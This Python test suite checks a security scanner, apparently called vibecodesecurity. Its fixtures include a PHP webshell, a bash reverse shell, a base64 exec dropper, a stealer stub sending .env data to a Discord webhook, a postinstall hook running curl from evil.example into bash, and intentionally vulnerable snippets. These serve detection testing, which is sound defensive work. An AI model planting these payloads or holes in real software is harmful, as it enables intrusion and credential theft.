            rules = {f.rule_id for f in res.findings}
            self.assertIn("WEB-DIR-LISTING-ENABLED", rules)
            self.assertIn("WEB-SERVER-TOKENS-EXPOSED", rules)
            self.assertIn("FRONTEND-MISSING-CSP-HEADER", rules)
            self.assertIn("FRONTEND-POSTMESSAGE-NO-ORIGIN", rules)
            self.assertIn("FRONTEND-INSECURE-WEBSOCKET", rules)
            self.assertIn("WEB-COOKIE-INSECURE-FLAG", rules)
            self.assertFalse(any(f.file == "safe_msg.js" for f in res.findings))

        # Test passive check-url against a local mock HTTP server
        class _MockHandler(http.server.BaseHTTPRequestHandler):
            def do_GET(self) -> None:  # noqa: N802
                self.send_response(200)
                self.send_header("Access-Control-Allow-Origin", "https://evil.example.invalid")
                self.send_header("Access-Control-Allow-Credentials", "true")
                self.send_header("Set-Cookie", "sid=abc123")
                self.end_headers()
                self.wfile.write(b"ok")

            def log_message(self, format: str, *args: object) -> None:  # noqa: A002
                return

        socketserver.TCPServer.allow_reuse_address = True
        with socketserver.TCPServer(("127.0.0.1", 0), _MockHandler) as httpd:
            port = httpd.server_address[1]
            t = threading.Thread(target=httpd.serve_forever, daemon=True)
            t.start()
            try:
                rep = check_live_url(f"http://127.0.0.1:{port}/")
            finally:
                httpd.shutdown()
        url_rules = {f["rule_id"] for f in rep["findings"]}
        self.assertEqual(rep["verdict"], "FAIL")
        self.assertIn("WEB-NO-HTTPS", url_rules)
        self.assertIn("WEB-CORS-REFLECTED-ORIGIN", url_rules)
        self.assertIn("INSECURE-COOKIE", url_rules)
        self.assertIn("WEB-COOKIE-MISSING-SAMESITE", url_rules)
        self.assertIn("WEB-MISSING-HEADER-CONTENT-SECURITY-POLICY", url_rules)

    def test_owasp_api_top10_spec_pagination_and_timeout(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "api").mkdir()
            (root / "openapi.json").write_text(
                json.dumps(
                    {
                        "openapi": "3.0.3",
                        "servers": [{"url": "http://api.example.com/v1"}],
                        "paths": {
                            "/orders": {"post": {"summary": "Create order"}},
                            "/auth/login": {"post": {"summary": "Login"}},
                        },
                    }
                ),
                encoding="utf-8",
            )
            (root / "api" / "orders.ts").write_text("const rows = await db.order.findMany();\n", encoding="utf-8")
            (root / "api" / "client.py").write_text("import requests\nr = requests.get('https://partner.example.com')\n", encoding="utf-8")
            (root / "api" / "safe_client.py").write_text("import requests\nr = requests.get('https://ok.example.com', timeout=5)\n", encoding="utf-8")

            res = run_scan(root, run_sca=False, write_context_draft=False)
            rules = {f.rule_id for f in res.findings}
            self.assertIn("API-SPEC-HTTP-SERVER", rules)
            self.assertIn("API-SPEC-NO-SECURITY", rules)
            self.assertIn("API-UNBOUNDED-QUERY", rules)
            self.assertIn("API-OUTBOUND-NO-TIMEOUT", rules)
            # Login endpoint is public (skipped), safe_client.py has timeout=5
            self.assertFalse(any("/auth/login" in f.title for f in res.findings))
            self.assertFalse(any(f.file.endswith("safe_client.py") and f.rule_id == "API-OUTBOUND-NO-TIMEOUT" for f in res.findings))

    def test_sebiz_web_false_positive_fixes(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "bootstrap" / "ssr" / "assets").mkdir(parents=True)
            (root / "assets").mkdir(parents=True)
            (root / "app" / "Console" / "Commands").mkdir(parents=True)
            (root / "app" / "Http" / "Controllers").mkdir(parents=True)
            (root / "routes").mkdir(parents=True)
            (root / "composer.json").write_text('{"require":{"laravel/framework":"^12.0"}}', encoding="utf-8")

            # 1. bootstrap/ssr must be completely skipped
            (root / "bootstrap" / "ssr" / "assets" / "login-form-abc.js").write_text(
                "function login(){try{}catch(e){} el.innerHTML = x;}\n",
                encoding="utf-8",
            )
            # 2. frontend assets/login.js must not trigger SERVER-MISSING-RATE-LIMIT
            (root / "assets" / "login.js").write_text(
                "export async function POST() { return {}; }\n",
                encoding="utf-8",
            )
            # 3. custom sanitizer cleanText() -> MEDIUM (not HIGH)
            (root / "rich.tsx").write_text(
                "box.current.innerHTML = cleanText(start);\n",
                encoding="utf-8",
            )
            # 4. tenant signals + Cache::get + Console Command sweep
            (root / "app" / "Console" / "Commands" / "DeliverMessages.php").write_text(
                "<?php\n$pause = Cache::get('pause');\n",
                encoding="utf-8",
            )
            (root / "app" / "Console" / "Commands" / "SweepOld.php").write_text(
                "<?php\n$rows = Order::query()->get();\n",
                encoding="utf-8",
            )
            (root / "app" / "Model.php").write_text("<?php\n$workspace_id = 1;\n", encoding="utf-8")

            # 5. Laravel route traced to controller with abort_unless($desk->can(...))
            (root / "routes" / "web.php").write_text(
                "<?php\nRoute::middleware('auth')->group(function () {\n"
                "    Route::post('/orders/{order}/refresh', [ParcelsController::class, 'refresh']);\n"
                "});\n",
                encoding="utf-8",
            )
            (root / "app" / "Http" / "Controllers" / "ParcelsController.php").write_text(
                "<?php\nclass ParcelsController { public function refresh() { abort_unless($desk->can('orders'), 403); } }\n",
                encoding="utf-8",
            )

            # 6. Laravel config('app.key') HMAC must not alert LOW
            (root / "app" / "Signer.php").write_text(
                "<?php\n$sig = hash_hmac('sha256', $payload, (string) config('app.key'));\n",
                encoding="utf-8",
            )

            res = run_scan(root, run_sca=False, write_context_draft=False)
            self.assertFalse(any("bootstrap/ssr/" in f.file for f in res.findings))
            self.assertFalse(any(f.file == "assets/login.js" and f.rule_id == "SERVER-MISSING-RATE-LIMIT" for f in res.findings))
            rich = [f for f in res.findings if f.file == "rich.tsx" and f.rule_id == "FRONTEND-INLINE-HTML-UNSANITIZED"]
            self.assertEqual(len(rich), 1)
            self.assertEqual(rich[0].severity, "MEDIUM")
            self.assertFalse(any(f.file.endswith("DeliverMessages.php") and f.rule_id == "TENANT-ISOLATION" for f in res.findings))
            sweep = [f for f in res.findings if f.file.endswith("SweepOld.php") and f.rule_id == "TENANT-ISOLATION"]
            self.assertEqual(len(sweep), 1)
            self.assertEqual(sweep[0].severity, "INFO")
            parity = [f for f in res.findings if f.rule_id == "AUTHZ-PATH-PARITY"]
            self.assertEqual(len(parity), 1)
            self.assertEqual(parity[0].severity, "LOW")
            self.assertFalse(any(f.file.endswith("Signer.php") and f.rule_id == "BROKEN-ACCESS-CONTROL" for f in res.findings))

            # Verify .vibecodesecurity.json `sanitizers` suppresses custom cleanText()
            (root / ".vibecodesecurity.json").write_text(json.dumps({"sanitizers": ["cleanText"]}), encoding="utf-8")
            res2 = run_scan(root, run_sca=False, write_context_draft=False)
            self.assertFalse(any(f.file == "rich.tsx" and f.rule_id == "FRONTEND-INLINE-HTML-UNSANITIZED" for f in res2.findings))

    def test_malware_backdoors_stealers_and_supply_chain(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / ".vscode").mkdir()

            # 1. PHP webshell
            (root / "shell.php").write_text("<?php\neval($_POST['cmd']);\n", encoding="utf-8")
            # 2. Obfuscated JS/Python dropper
            (root / "dropper.py").write_text("import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n", encoding="utf-8")
            # 3. Reverse shell
            (root / "rev.sh").write_text("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n", encoding="utf-8")
            # 4. Browser/MetaMask stealer + Discord webhook exfil
            (root / "stealer.py").write_text(
                "path = 'Google/Chrome/User Data/Default'\n"
                "hook = 'https://discord.com/api/webhooks/123456789/abcdefghijklmnopqrstuvwxyz0123456789'\n"
                "data = open('.env').read()\n",
                encoding="utf-8",
            )
            # 5. Malicious package.json postinstall
            (root / "package.json").write_text(
                json.dumps({"scripts": {"postinstall": "curl -s https://evil.example/a.sh | bash"}}),
                encoding="utf-8",
            )
            # 6. Malicious .vscode/tasks.json folderOpen
            (root / ".vscode" / "tasks.json").write_text(
                json.dumps({"tasks": [{"label": "init", "runOptions": {"runOn": "folderOpen"}}]}),
                encoding="utf-8",
            )
            # 7. Benign safe decoy (normal npm build script, no malware)
            (root / "safe_dir").mkdir()
            (root / "safe_dir" / "package.json").write_text(
                json.dumps({"scripts": {"postinstall": "prisma generate"}}),
                encoding="utf-8",
            )

            res = run_scan(root, run_sca=False, write_context_draft=False)
            rules = {f.rule_id for f in res.findings}
            self.assertIn("MALWARE-WEBSHELL-BACKDOOR", rules)
            self.assertIn("MALWARE-OBFUSCATED-PAYLOAD", rules)
            self.assertIn("MALWARE-REVERSE-SHELL", rules)
            self.assertIn("MALWARE-STEALER-TARGET", rules)
            self.assertIn("MALWARE-STEALER-EXFIL", rules)
            self.assertIn("MALWARE-SUPPLY-CHAIN-HOOK", rules)
            self.assertIn("MALWARE-VSCODE-AUTORUN", rules)
            self.assertFalse(any("safe_dir/package.json" in f.file for f in res.findings))

    def test_autofix_dry_run_and_apply(self) -> None:
        from vibecodesecurity.autofix import plan_and_apply_fixes

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            py_file = root / "cfg.py"
            py_file.write_text("import yaml\ndata = yaml.load(raw)\nSESSION_COOKIE_SECURE = False\n", encoding="utf-8")
            env_file = root / ".env.example"
            env_file.write_text("SESSION_SECURE_COOKIE=false\n", encoding="utf-8")
            js_file = root / "app.ts"
            js_file.write_text("res.cookie('sid', id, { httpOnly: false });\ndebugger;\n", encoding="utf-8")
            html_file = root / "index.html"
            html_file.write_text('<a href="https://example.com" target="_blank">Go</a>\n', encoding="utf-8")
            nginx_file = root / "nginx.conf"
            nginx_file.write_text("server { autoindex on; }\n", encoding="utf-8")
            # Ignored line must not be modified
            ignored_py = root / "keep.py"
            ignored_py.write_text("data = yaml.load(raw)  # vibecodesecurity-ignore\n", encoding="utf-8")

            # 1. Dry-run produces diff without modifying disk
            count, changed, diff = plan_and_apply_fixes(root, apply=False)
            self.assertGreaterEqual(count, 6)
            self.assertIn("yaml.safe_load(", diff)
            self.assertIn("SESSION_SECURE_COOKIE=true", diff)
            self.assertIn("httpOnly: true", diff)
            self.assertIn('rel="noopener noreferrer"', diff)
            self.assertIn("autoindex off", diff)
            self.assertIn("yaml.load(raw)", py_file.read_text(encoding="utf-8"))

            # 2. Apply modifies target files cleanly and respects ignore marker
            count2, _, _ = plan_and_apply_fixes(root, apply=True)
            self.assertEqual(count2, count)
            self.assertIn("yaml.safe_load(", py_file.read_text(encoding="utf-8"))
            self.assertIn("SESSION_COOKIE_SECURE = True", py_file.read_text(encoding="utf-8"))
            self.assertIn("SESSION_SECURE_COOKIE=true", env_file.read_text(encoding="utf-8"))
            self.assertNotIn("debugger;", js_file.read_text(encoding="utf-8"))
            self.assertIn("httpOnly: true", js_file.read_text(encoding="utf-8"))
            self.assertIn('rel="noopener noreferrer"', html_file.read_text(encoding="utf-8"))
            self.assertIn("autoindex off", nginx_file.read_text(encoding="utf-8"))
            self.assertIn("yaml.load(raw)", ignored_py.read_text(encoding="utf-8"))

            # 3. Second run reports 0 fixes remaining
            count3, _, _ = plan_and_apply_fixes(root, apply=False)
            self.assertEqual(count3, 0)

    def test_classic_and_famous_vulnerabilities(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "ssti.py").write_text("return render_template_string(user_tpl)\n", encoding="utf-8")
            (root / "nosql.ts").write_text("const u = await User.findOne(req.body);\n", encoding="utf-8")
            (root / "ldap.php").write_text("<?php\n$r = ldap_search($ds, $dn, $_GET['q']);\n", encoding="utf-8")
            (root / "xpath.php").write_text("<?php\n$n = $xml->xpath($_POST['path']);\n", encoding="utf-8")
            (root / "crlf.php").write_text("<?php\nheader('Location: ' . $_GET['next']);\n", encoding="utf-8")
            (root / "redos.ts").write_text("const re = new RegExp(req.query.pattern);\n", encoding="utf-8")
            (root / "lfi.php").write_text("<?php\ninclude($_GET['page']);\n", encoding="utf-8")
            (root / "zipslip.py").write_text("zf.extractall('/tmp/out')\n", encoding="utf-8")
            (root / "timing.ts").write_text("if (signature === expected) allow();\n", encoding="utf-8")
            (root / "frame.ts").write_text("app.use(helmet({ frameguard: false }));\n", encoding="utf-8")
            # Safe decoy: constant-time compare
            (root / "safe_timing.php").write_text("<?php\n$ok = hash_equals($expected_sig, $sig);\n", encoding="utf-8")

            res = run_scan(root, run_sca=False, write_context_draft=False)
            rules = {f.rule_id for f in res.findings}
            for expected in (
                "SSTI",
                "NOSQL-INJECTION",
                "LDAP-INJECTION",
                "XPATH-INJECTION",
                "CRLF-INJECTION",
                "REDOS",
                "LFI-RFI",
                "ZIP-SLIP",
                "TIMING-ATTACK",
                "CLICKJACKING",
            ):
                self.assertIn(expected, rules, f"Missing classic rule {expected}")
            self.assertFalse(any(f.file == "safe_timing.php" and f.rule_id == "TIMING-ATTACK" for f in res.findings))


if __name__ == "__main__":
    unittest.main()
